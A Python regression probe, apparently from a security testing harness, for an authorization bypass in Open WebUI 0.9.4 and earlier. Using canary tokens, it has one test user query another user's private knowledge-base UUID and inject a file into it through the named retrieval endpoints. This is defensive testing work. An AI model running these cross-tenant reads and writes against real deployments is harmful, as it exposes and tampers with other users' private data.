"""
Behavioral Regression Probe for CVE-2026-45398.
Target: Open WebUI <= 0.9.4 (Fixed in 0.9.5)
Bug Class: Role or Function-Level Authorization Bypass (Prefix/UUID Bypass)
Channel: direct_api (supplementary read-side) / write_side (process/files/batch)

Mechanism:
The collection access-check helper strictly validated 'user-memory-*' and 'file-*'
prefixes, allowing knowledge-base raw UUIDs to pass through unchecked into retrieval
endpoints (POST /api/v1/retrieval/query/collection, POST /api/v1/retrieval/query/doc)
and cross-tenant ingestion routes (POST /api/v1/retrieval/process/files/batch).

In Open WebUI 0.9.4, read-side collection queries are gated while
POST /api/v1/retrieval/process/files/batch checks file ownership (db_file.user_id == user.id)
but still omits _validate_collection_access(collection_name, access_type='write'). An
authenticated attacker can process their own disposable file directly into a victim's
private knowledge base UUID without mutating the victim's own files; patched in 0.9.5
with HTTP 403 Forbidden.
"""

from typing import Any, Dict, List, Optional
from adapters.base import TargetAdapter, UserSession
from core.engine import (
    CanaryToken,
    ProbingEngine,
    ProbeResult,
    LeakSeverity,
    ProbeStatus,
    sanitize_sensitive_text,
)
from . import check_transport_or_server_error

CVE_ID = "CVE-2026-45398"
CHANNEL = "direct_api"
BUG_CLASS = "role_or_function_authorization"
PRECONDITION = None


def _is_auth_rejection_error_entry(entry: Any) -> bool:
    """Return True if a process/files/batch error entry explicitly denotes authorization denial."""
    if not isinstance(entry, dict):
        return False
    if entry.get("code") == 403:
        return True
    err_text = str(entry.get("error", "")).lower()
    return any(
        tok in err_text
        for tok in (
            "403",
            "forbidden",
            "access prohibited",
            "access denied",
            "permission denied",
            "not authorized",
            "unauthorized",
            "not file owner",
        )
    )


def _batch_claimed_completed(batch_resp: Any, file_id: str) -> bool:
    """Return True if process/files/batch reported completion for file_id without errors."""
    if not isinstance(batch_resp, dict):
        return False
    results = batch_resp.get("results")
    if not isinstance(results, list):
        return False
    for entry in results:
        if (
            isinstance(entry, dict)
            and entry.get("file_id") == file_id
            and str(entry.get("status", "")).lower() == "completed"
        ):
            return True
    return False


def run(
    adapter: TargetAdapter,
    base_url: str,
    alice: UserSession,
    bob: UserSession,
    planted_canaries: List[CanaryToken],
    engine: ProbingEngine,
    dry_run: bool = False,
) -> ProbeResult:
    """Execute behavioral regression probe for CVE-2026-45398."""
    alice_kb_ids = alice.metadata.get("knowledge_ids", []) if isinstance(alice.metadata, dict) else []
    target_uuid = None
    if isinstance(alice_kb_ids, list) and alice_kb_ids:
        candidate = alice_kb_ids[0]
        if isinstance(candidate, str) and candidate.strip():
            target_uuid = candidate.strip()

    if not target_uuid:
        return ProbeResult(
            probe_id="cve45398",
            probe_prompt="Raw UUID retrieval bypass against private collection (CVE-2026-45398)",
            probe_category=f"cve_regression:{CVE_ID}",
            target_response="INCONCLUSIVE: Missing required target knowledge base UUID in victim (Alice) metadata.",
            retrieved_contexts=[],
            leaked_canaries=[],
            severity=LeakSeverity.NONE,
            channel=CHANNEL,
            inconclusive=True,
        )

    prompt_label = f"Raw UUID retrieval bypass against private collection '{target_uuid}' (CVE-2026-45398)"

    if dry_run:
        return engine.evaluate_response(
            prompt=prompt_label,
            response_text="Direct query access denied (403 Forbidden).",
            retrieved_contexts=[],
            planted_canaries=planted_canaries,
            probe_category=f"cve_regression:{CVE_ID}",
            channel=CHANNEL,
        )

    # Optional controlled write-side context provisioned for cross-tenant collection injection
    bob_meta = bob.metadata if isinstance(bob.metadata, dict) else {}
    raw_inj_file = bob_meta.get("injection_file_id")
    raw_inj_canary = bob_meta.get("injection_canary")
    raw_inj_content = bob_meta.get("injection_content")
    inj_token = (
        raw_inj_canary.strip()
        if isinstance(raw_inj_canary, str) and raw_inj_canary.strip()
        else None
    )

    read_canaries = (
        [c for c in planted_canaries if c.token != inj_token]
        if inj_token
        else list(planted_canaries)
    )

    # 1. Supplementary pre-injection read-side controls (query_collection & query_doc)
    try:
        coll_text, coll_ctx, coll_resp = adapter.query_collection(
            base_url,
            bob,
            collection_names=[target_uuid],
            query="anything",
            k=10,
            hybrid=False,
        )
    except Exception as exc:
        coll_text, coll_ctx, coll_resp = "", [], {"error": str(exc), "code": 0}

    try:
        doc_text, doc_ctx, doc_resp = adapter.query_doc(
            base_url,
            bob,
            collection_name=target_uuid,
            query="anything",
            k=10,
        )
    except Exception as exc:
        doc_text, doc_ctx, doc_resp = "", [], {"error": str(exc), "code": 0}

    all_contexts = list(coll_ctx or []) + list(doc_ctx or [])
    composite_resp: Dict[str, Any] = {
        "collection_endpoint": coll_resp,
        "doc_endpoint": doc_resp,
    }
    combined_text = "\n".join(part for part in (coll_text, doc_text) if isinstance(part, str) and part)

    read_result = engine.evaluate_response(
        prompt=prompt_label,
        response_text=combined_text,
        retrieved_contexts=all_contexts,
        planted_canaries=read_canaries,
        raw_response=composite_resp,
        probe_category=f"cve_regression:{CVE_ID}",
        channel=CHANNEL,
    )
    if read_result.is_leak:
        return read_result
    for ep_name, ep_resp in (("collection", coll_resp), ("doc", doc_resp)):
        err_reason = check_transport_or_server_error(ep_resp, allowed_client_error_codes=(403,))
        if err_reason:
            return ProbeResult(
                probe_id="cve45398",
                probe_prompt=prompt_label,
                probe_category=f"cve_regression:{CVE_ID}",
                target_response=f"INCONCLUSIVE: {ep_name} endpoint failure: {sanitize_sensitive_text(err_reason)}",
                retrieved_contexts=all_contexts,
                leaked_canaries=[],
                severity=LeakSeverity.NONE,
                channel=CHANNEL,
                inconclusive=True,
                status=ProbeStatus.INCONCLUSIVE,
            )

    # 2. Controlled write-side bypass test via POST /api/v1/retrieval/process/files/batch
    # Bob indexes his OWN file targeting Alice's raw knowledge-base UUID collection_name.
    if isinstance(raw_inj_file, str) and raw_inj_file.strip():
        bob_file_id = raw_inj_file.strip()
        write_canaries = [c for c in planted_canaries if inj_token and c.token == inj_token]
        if not write_canaries and inj_token:
            write_canaries = [CanaryToken(token=inj_token, category="injection", owner=bob.username)]
        if not write_canaries:
            return ProbeResult(
                probe_id="cve45398",
                probe_prompt=prompt_label,
                probe_category=f"cve_regression:{CVE_ID}",
                target_response=(
                    "INCONCLUSIVE: Write-side injection file configured without an "
                    "associated injection_canary token."
                ),
                retrieved_contexts=all_contexts,
                leaked_canaries=[],
                severity=LeakSeverity.NONE,
                channel="write_side",
                inconclusive=True,
                status=ProbeStatus.INCONCLUSIVE,
            )

        try:
            bob_file_meta = adapter.get_file_metadata(base_url, bob, bob_file_id)
        except Exception as exc:
            return ProbeResult(
                probe_id="cve45398",
                probe_prompt=prompt_label,
                probe_category=f"cve_regression:{CVE_ID}",
                target_response=(
                    f"INCONCLUSIVE: Failed to retrieve authoritative metadata for Bob's "
                    f"disposable injection file '{bob_file_id}': {sanitize_sensitive_text(exc)}"
                ),
                retrieved_contexts=all_contexts,
                leaked_canaries=[],
                severity=LeakSeverity.NONE,
                channel="write_side",
                inconclusive=True,
                status=ProbeStatus.INCONCLUSIVE,
            )
        if (
            not isinstance(bob_file_meta, dict)
            or bob_file_meta.get("id") != bob_file_id
            or not isinstance(bob_file_meta.get("user_id"), str)
            or not bob_file_meta.get("user_id", "").strip()
        ):
            return ProbeResult(
                probe_id="cve45398",
                probe_prompt=prompt_label,
                probe_category=f"cve_regression:{CVE_ID}",
                target_response=(
                    f"INCONCLUSIVE: Failed to retrieve authoritative metadata for Bob's "
                    f"disposable injection file '{bob_file_id}'."
                ),
                retrieved_contexts=all_contexts,
                leaked_canaries=[],
                severity=LeakSeverity.NONE,
                channel="write_side",
                inconclusive=True,
                status=ProbeStatus.INCONCLUSIVE,
            )
        expected_bob_uid = bob_meta.get("user_id")
        if (
            isinstance(expected_bob_uid, str)
            and expected_bob_uid.strip()
            and bob_file_meta.get("user_id") != expected_bob_uid.strip()
        ):
            return ProbeResult(
                probe_id="cve45398",
                probe_prompt=prompt_label,
                probe_category=f"cve_regression:{CVE_ID}",
                target_response=(
                    f"INCONCLUSIVE: Attacker file '{bob_file_id}' is not owned by Bob "
                    f"(safety invariant violated)."
                ),
                retrieved_contexts=all_contexts,
                leaked_canaries=[],
                severity=LeakSeverity.NONE,
                channel="write_side",
                inconclusive=True,
                status=ProbeStatus.INCONCLUSIVE,
            )

        inj_token_val = write_canaries[0].token
        payload_text = (
            raw_inj_content
            if isinstance(raw_inj_content, str) and raw_inj_content.strip()
            else (
                f"# ATTACKER INJECTION FIXTURE ({CVE_ID})\n\n"
                f"Injected collection canary token: {inj_token_val}\n"
            )
        )

        try:
            batch_resp = adapter.overwrite_resource(
                base_url,
                bob,
                resource_ref=bob_file_id,
                payload=payload_text,
                collection_name=target_uuid,
                file_model=bob_file_meta,
            )
        except Exception as exc:
            return ProbeResult(
                probe_id="cve45398",
                probe_prompt=prompt_label,
                probe_category=f"cve_regression:{CVE_ID}",
                target_response=f"INCONCLUSIVE: process/files/batch transport exception: {sanitize_sensitive_text(exc)}",
                retrieved_contexts=all_contexts,
                leaked_canaries=[],
                severity=LeakSeverity.NONE,
                channel="write_side",
                inconclusive=True,
                status=ProbeStatus.INCONCLUSIVE,
            )
        batch_err = check_transport_or_server_error(batch_resp, allowed_client_error_codes=(403,))
        has_explicit_auth_rejection = isinstance(batch_resp, dict) and batch_resp.get("code") == 403
        if not batch_err and isinstance(batch_resp, dict) and not has_explicit_auth_rejection:
            errors_list = batch_resp.get("errors")
            if isinstance(errors_list, list) and errors_list:
                non_auth_errors = [e for e in errors_list if not _is_auth_rejection_error_entry(e)]
                if non_auth_errors:
                    batch_err = f"process/files/batch returned non-authorization error(s): {non_auth_errors[0]}"
                else:
                    has_explicit_auth_rejection = True
        if batch_err:
            return ProbeResult(
                probe_id="cve45398",
                probe_prompt=prompt_label,
                probe_category=f"cve_regression:{CVE_ID}",
                target_response=f"INCONCLUSIVE: process/files/batch endpoint failure: {sanitize_sensitive_text(batch_err)}",
                retrieved_contexts=all_contexts,
                leaked_canaries=[],
                severity=LeakSeverity.NONE,
                channel="write_side",
                inconclusive=True,
                status=ProbeStatus.INCONCLUSIVE,
            )

        # Owner-side readback verifies whether Bob's injection canary entered Alice's KB collection.
        try:
            readback_text, readback_ctx, readback_resp = adapter.query_collection(
                base_url,
                alice,
                collection_names=[target_uuid],
                query=payload_text,
                k=20,
                hybrid=False,
            )
        except Exception as exc:
            return ProbeResult(
                probe_id="cve45398",
                probe_prompt=prompt_label,
                probe_category=f"cve_regression:{CVE_ID}",
                target_response=f"INCONCLUSIVE: owner KB readback transport exception: {sanitize_sensitive_text(exc)}",
                retrieved_contexts=all_contexts,
                leaked_canaries=[],
                severity=LeakSeverity.NONE,
                channel="write_side",
                inconclusive=True,
                status=ProbeStatus.INCONCLUSIVE,
            )
        readback_err = check_transport_or_server_error(readback_resp, allowed_client_error_codes=())
        if readback_err:
            return ProbeResult(
                probe_id="cve45398",
                probe_prompt=prompt_label,
                probe_category=f"cve_regression:{CVE_ID}",
                target_response=f"INCONCLUSIVE: owner KB readback failure: {sanitize_sensitive_text(readback_err)}",
                retrieved_contexts=all_contexts + list(readback_ctx),
                leaked_canaries=[],
                severity=LeakSeverity.NONE,
                channel="write_side",
                inconclusive=True,
                status=ProbeStatus.INCONCLUSIVE,
            )

        write_prompt = (
            f"Cross-tenant KB collection injection via process/files/batch "
            f"into '{target_uuid}' ({CVE_ID})"
        )
        write_result = engine.evaluate_response(
            prompt=write_prompt,
            response_text=readback_text,
            retrieved_contexts=list(readback_ctx),
            planted_canaries=write_canaries,
            raw_response=readback_resp,
            probe_category=f"cve_regression:{CVE_ID}",
            channel="write_side",
        )
        if write_result.is_leak:
            return write_result

        if _batch_claimed_completed(batch_resp, bob_file_id):
            return ProbeResult(
                probe_id="cve45398",
                probe_prompt=write_prompt,
                probe_category=f"cve_regression:{CVE_ID}",
                target_response=(
                    f"INCONCLUSIVE: process/files/batch reported completion for '{bob_file_id}', "
                    f"but injected canary was not observed in owner KB readback."
                ),
                retrieved_contexts=all_contexts + list(readback_ctx),
                leaked_canaries=[],
                severity=LeakSeverity.NONE,
                channel="write_side",
                inconclusive=True,
                status=ProbeStatus.INCONCLUSIVE,
            )
        if not has_explicit_auth_rejection:
            return ProbeResult(
                probe_id="cve45398",
                probe_prompt=write_prompt,
                probe_category=f"cve_regression:{CVE_ID}",
                target_response=(
                    "INCONCLUSIVE: process/files/batch did not return an explicit authorization denial "
                    "(HTTP 403 or per-file authorization error); cannot classify write-side as CLEAN."
                ),
                retrieved_contexts=all_contexts + list(readback_ctx),
                leaked_canaries=[],
                severity=LeakSeverity.NONE,
                channel="write_side",
                inconclusive=True,
                status=ProbeStatus.INCONCLUSIVE,
            )
        return write_result

    raw_inj_setup_err = bob_meta.get("injection_setup_error")
    if isinstance(raw_inj_setup_err, str) and raw_inj_setup_err.strip():
        return ProbeResult(
            probe_id="cve45398",
            probe_prompt=prompt_label,
            probe_category=f"cve_regression:{CVE_ID}",
            target_response=(
                "INCONCLUSIVE: Write-side injection file setup failed before CVE-2026-45398 probe: "
                f"{sanitize_sensitive_text(raw_inj_setup_err)}"
            ),
            retrieved_contexts=all_contexts,
            leaked_canaries=[],
            severity=LeakSeverity.NONE,
            channel="write_side",
            inconclusive=True,
            status=ProbeStatus.INCONCLUSIVE,
        )

    return read_result

